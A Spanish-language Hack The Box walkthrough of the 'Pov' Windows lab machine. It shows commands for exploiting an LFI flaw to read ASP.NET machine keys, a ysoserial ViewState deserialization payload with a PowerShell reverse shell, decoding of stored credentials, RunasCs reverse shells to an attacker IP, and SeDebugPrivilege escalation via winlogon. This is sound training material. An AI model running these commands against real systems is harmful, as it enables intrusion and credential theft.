---
creator: nohh022
pubDatetime: 2026-11-30T01:00:00Z
title: Pov HTB
slug: pov-htb
platform: HTB
ogImage: ../../assets/images/htb/pov/pov.jpg
featured: false
tags:
  - windows server 
  - lfi
  - deserialization attack
  - asp.net
  - SeDebugPrivesc
description:
  Write up de la máquina Pov de la plataforma Hack The Box (HTB)
---

## Información General

![logo](../../assets/images/htb/pov/pov.jpg)

## Table of contents

## Enumeración

La máquina Pov tiene la ip **10.129.95.62**  

### Descubrimiento de Puertos

Vamos a empezar enumerando todos los puertos abiertos de la máquina, así como los servicios y las versiones que se están ejecutando en ellos mediante la herramienta **nmap**.

```bash
nmap -sS -p- --open -sCV --min-rate 5000 -n -Pn -oN target 10.129.95.62

PORT   STATE SERVICE VERSION
80/tcp open  http    Microsoft IIS httpd 10.0
| http-methods: 
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-title: pov.htb
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

### Puerto 80 (Web)

Agregamos la ip de la máquina junto al dominio **pov.htb** a nuestro **/etc/hosts**.

```bash
echo '10.129.95.62 pov.htb' | tee -a /etc/hosts
```

Accedemos con el navegador al dominio anterior y vemos la web de una empresa.

![home-web](../../assets/images/htb/pov/home-web.jpg)

Enumerando subdirectorios no encontramos nada, así que, procedemos a enumerar subdominios mediante la herramienta **ffuf**.

```bash
ffuf -c -u "http://pov.htb" -H "Host: FUZZ.pov.htb" \
-w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-110000.txt \
-fl 234

dev                     [Status: 302, Size: 152, Words: 9, Lines: 2, Duration: 147ms]
```

Encontramos el subdominio `dev` que agreamos al **/etc/hosts** para así poder ver su contenido.

```bash
echo '10.129.95.62 dev.pov.htb' | tee -a /etc/hosts
```

Accedemos al subdominio y vemos un blog personal de un desarrollador web llamado Stephen Fitz.

La web cuenta con dos apartados interesantes:
- Apartado para descargar un CV.
- Un directorio contact.aspx

![dev-web](../../assets/images/htb/pov/dev-web.jpg)

![contact](../../assets/images/htb/pov/contact.jpg)


## Explotación 
### Local File Inclusion (LFI)

Empleamos **Burpsuite** para interceptar la petición de descarga del CV y probamos a apuntar a diferentes archivos de Windows mediante su parámetro `file`.

Conseguimos leer el archivo `C:\Windows\System32\drivers\etc\hosts`

![lfi-etc-hosts](../../assets/images/htb/pov/lfi-etc-hosts.jpg)

El parámetro `file` es vulnerable a un **Local File Inclusion** (**LFI**). Vamos a tratar de leer el archivo de configuración de **ASP.NET** llamado **web.config**. Este archivo se ubicará en `C:\inetpub\wwwroot\dev`.

![lfi-web-config](../../assets/images/htb/pov/lfi-web-config.jpg)

```xml
<configuration>
  <system.web>
    <customErrors mode="On" defaultRedirect="default.aspx" />
    <httpRuntime targetFramework="4.5" />
    <machineKey decryption="AES" decryptionKey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" validation="SHA1" validationKey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" />
  </system.web>
    <system.webServer>
        <httpErrors>
            <remove statusCode="403" subStatusCode="-1" />
            <error statusCode="403" prefixLanguageFilePath="" path="http://dev.pov.htb:8080/portfolio" responseMode="Redirect" />
        </httpErrors>
        <httpRedirect enabled="true" destination="http://dev.pov.htb/portfolio" exactDestination="false" childOnly="true" />
    </system.webServer>
</configuration>
```

### Deserialization Attack

Buscando sobre vulnerabilidades de **STATEVIEW** en **ASP.NET** encontramos un ataque de deserialización a través del parámetro **__STATEVIEW**.

Un ataque de deserialización es un tipo de vulnerabilidad que se produce cuando una aplicación procesa datos serializados sin validar su contenido, lo que puede permitir a un atacante manipular los objetos reconstruidos.

Este artículo explica su explotación.

- https://www.claranet.com/us/blog/2019-06-13-exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserialnet

El primer paso para realizar dicho ataque es descargar **ysoserial.exe** de su repositorio de Github:

- https://github.com/pwntester/ysoserial.net

Ahora bien, para poder utilizar este ejecutable de **Windows** tenemos dos opciones:
- Emplear Windows, ya sea como host principal o en una máquina virtual.
- Instalar **wine** en nuestro kali u otra distribución de linux.

En nuestro caso, vamos a emplear una máquina virtual de **Windows**. Es importante deshabilitar el **Windows Defender** en ella.

Generamos el payload con **ysoserial.exe** pasándole las variables que habíamos obtenido en el archivo web.config y una reverse shell de powershell en base64, que será ejecutada durante la deserialización.

```powershell
ysoserial.exe -p ViewState -g TextFormattingRunProperties --path="/portfolio/contact.aspx" --decryptionalg="AES" --decryptionkey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" --validationalg="SHA1" --validationkey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" -c "powershell -e JABjAGwAaQBlAG4AdAA...<SNIP>...ABvAHMAZQAoACkA"
```

Ahora nos ponemos en escucha con **Netcat** y **rlwrap** para tener una terminal más funcional.

```bash
rlwrap nc -nlvp 4444
```

A continuación, enviamos el payload generado mediante **ysoserial** a través del parámetro `__STATEVIEW` incluido en la petición del formulario `contact.aspx`.

![viewstate-payload-burp](../../assets/images/htb/pov/viewstate-payload-burp.jpg)

Recibimos la reverse shell como el usuario **sfitz**.

## Movimiento Lateral
### Alaading

En el directorio **Documents** de **sfitz** encontramos un archivo **connection.xml** que contiene las credenciales codificadas con Powershell del usuario **alaading**

```xml
<Objs Version="1.1.0.1" xmlns="http://schemas.microsoft.com/powershell/2004/04">
  <Obj RefId="0">
    <TN RefId="0">
      <T>System.Management.Automation.PSCredential</T>
      <T>System.Object</T>
    </TN>
    <ToString>System.Management.Automation.PSCredential</ToString>
    <Props>
      <S N="UserName">alaading</S>
      <SS N="Password">01000000d08c9ddf0115d1118c7a00c04fc297eb01000000cdfb54340c2929419cc739fe1a35bc88000000000200000000001066000000010000200000003b44db1dda743e1442e77627255768e65ae76e179107379a964fa8ff156cee21000000000e8000000002000020000000c0bd8a88cfd817ef9b7382f050190dae03b7c81add6b398b2d32fa5e5ade3eaa30000000a3d1e27f0b3c29dae1348e8adf92cb104ed1d95e39600486af909cf55e2ac0c239d4f671f79d80e425122845d4ae33b240000000b15cd305782edae7a3a75c7e8e3c7d43bc23eaae88fde733a28e1b9437d3766af01fdf6f2cf99d2a23e389326c786317447330113c5cfa25bc86fb0c6e1edda6</SS>
    </Props>
  </Obj>
</Objs>
```

Empleamos Powershell para decodificarlas.

```powershell 
PS C:\Users\sfitz\Documents> $password="01000000d08c9ddf0115d1118c7a00c04fc297eb01000000cdfb54340c2929419cc739fe1a35bc88000000000200000000001066000000010000200000003b44db1dda743e1442e77627255768e65ae76e179107379a964fa8ff156cee21000000000e8000000002000020000000c0bd8a88cfd817ef9b7382f050190dae03b7c81add6b398b2d32fa5e5ade3eaa30000000a3d1e27f0b3c29dae1348e8adf92cb104ed1d95e39600486af909cf55e2ac0c239d4f671f79d80e425122845d4ae33b240000000b15cd305782edae7a3a75c7e8e3c7d43bc23eaae88fde733a28e1b9437d3766af01fdf6f2cf99d2a23e389326c786317447330113c5cfa25bc86fb0c6e1edda6"
PS C:\Users\sfitz\Documents> $securePass= ConvertTo-SecureString $password
PS C:\Users\sfitz\Documents> $cred = New-Object System.Management.Automation.PSCredential("alaading", $securePass)
PS C:\Users\sfitz\Documents> $cred.GetNetworkCredential().Password
f8gQ8fynP44ek1m3
```

Obtenemos en texto plano la contraseña **f8gQ8fynP44ek1m3**

La máquina no dispone de ningún puerto abierto para la administración remota, por lo que emplearemos **RunasCs.exe**, esta herramienta actúa similar a runas.exe de **Windows** que permite ejecutar comandos como otros usuarios.

Descargamos el ejecutable del repositorio de Github del usuario **antonioCoco**:

- https://github.com/antonioCoco/RunasCs/releases/tag/v1.5

Levantamos un servicip http con python en nuestra máquina y lo descargamos en el servidor de Windows mediante **curl.exe**.

```powershell
PS C:\Users\sfitz\Desktop> curl.exe http://10.10.XX.XXX/RunasCs.exe -o RunasCs.exe
```

Ahora, nos volvemos a poner en escucha en nuestra máquina y empleando **RunasCs.exe** nos enviamos una powershell utilizando las credenciales del usuario **alaading**.

```powershell
PS C:\Users\sfitz\Desktop> .\RunasCs.exe alaading f8gQ8fynP44ek1m3 powershell.exe -r 10.10.XX.XXX:4445

[+] Running in session 0 with process function CreateProcessWithLogonW()
[+] Using Station\Desktop: Service-0x0-5d3db$\Default
[+] Async process 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' with pid 4960 created in background.
``` 

Recibimos la shell como el usuario **alaading**.

```powershell
PS C:\Users\alaading\Desktop> whoami
whoami
pov\alaading
PS C:\Users\alaading\Desktop> dir
dir
    Directory: C:\Users\alaading\Desktop
Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-ar---       11/27/2026   1:45 AM             34 user.txt 
```

## Escalada de Privilegios
### Administrator

Consultamos los privilegios de nuestro nuevo usuario.

```powershell
PS C:\Users\alaading\Desktop> whoami /priv
whoami /priv
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                    State   
============================= ============================== ========
SeDebugPrivilege              Debug programs                 Enabled 
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled
```  

Tenemos habilitado el privilegio **SeDebugPrivilege**, que permite depurar cualquier proceso del sistema, incluso los pertenecientes a usuarios administradores.

Vamos a abusar de él para ejecutar comandos como **Administrator** y hacer que icacls conceda permisos de **Read & Execute** (**RX**) al usuario **alaading** sobre el directorio `C:\Users\Administrator` y sus respectivos archivos y subdirectorios.

Para ello, empleamos `SeDebugPrivesc.exe` perteneciente al repositorio de Github del usuario **bruno-1337**.

- https://github.com/bruno-1337/SeDebugPrivilege-Exploit/releases

Lo pasamos al servidor empleando nuevamente **curl.exe**.

```powershell
PS C:\Users\alaading\Desktop> curl.exe http://10.10.XX.XXX/SeDebugPrivesc.exe -o SeDebugPrivesc.exe
```

Ahora debemos obtener el **PID** del proceso **winlogon**, encargado de gestionar el inicio y cierre de las sesiones interacticas de los usuarios. Este proceso es ejecutado por el usuario **Administrator**.

```powershell
PS C:\Users\alaading\Desktop> ps winlogon
ps winlogon

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName                                                  
-------  ------    -----      -----     ------     --  -- -----------                                                  
    255      12     2628      16540       0.30    548   1 winlogon                                                     
``` 

Ejecutamos `SeDebugPrivesc.exe`, pasándole como argumentos el PID de winlogon y el comando que queremos ejecutar. Como se ha mencionado anteriormente, concederemos a nuestro usuario permisos de lectura y ejecución sobre el directorio del usuario **Administrator**. Dado que winlogon se ejecuta con los privilegios de **Administrator**, el comando también será ejecutado por dicho usuario.

```powershell
PS C:\Users\alaading\Desktop> .\SeDebugPrivesc.exe 548 'cmd.exe /c icacls "C:\Users\Administrator" /grant "alaading:(OI)(CI)RX"'
``` 

Ya podemos leer la flag de **root**.

```powershell
PS C:\Users\alaading\Desktop> dir C:\Users\Administrator\Desktop
dir C:\Users\Administrator\Desktop
    Directory: C:\Users\Administrator\Desktop
Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-ar---       11/30/2026   7:15 AM             34 root.txt  
```